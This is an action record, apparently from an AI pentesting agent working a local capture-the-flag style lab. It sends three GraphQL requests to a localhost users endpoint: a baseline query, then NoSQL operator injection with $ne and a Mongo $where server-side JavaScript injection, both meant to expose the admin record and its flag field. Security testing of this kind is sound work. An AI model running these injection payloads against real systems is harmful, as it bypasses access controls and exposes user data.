# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"inj_baseline_user1","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"username\\\\\\\": \\\\\\\"user1\\\\\\\"}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"对照组：username 精确等值过滤，预期仅返回 user1","tool_name":"do_http_request"},{"identifier":"inj_nosql_ne","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"username\\\\\\\": {\\\\\\\"$ne\\\\\\\": null}}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"注入组：用 $ne 操作符替代等值，验证操作符注入可绕过过滤并返回 admin","tool_name":"do_http_request"},{"identifier":"inj_where_admin","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"this.username=='admin'\\\\\\\"}}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"在 search 内注入 Mongo $where 服务端 JS 条件，验证可任意控制查询逻辑","tool_name":"do_http_request"}]}
```

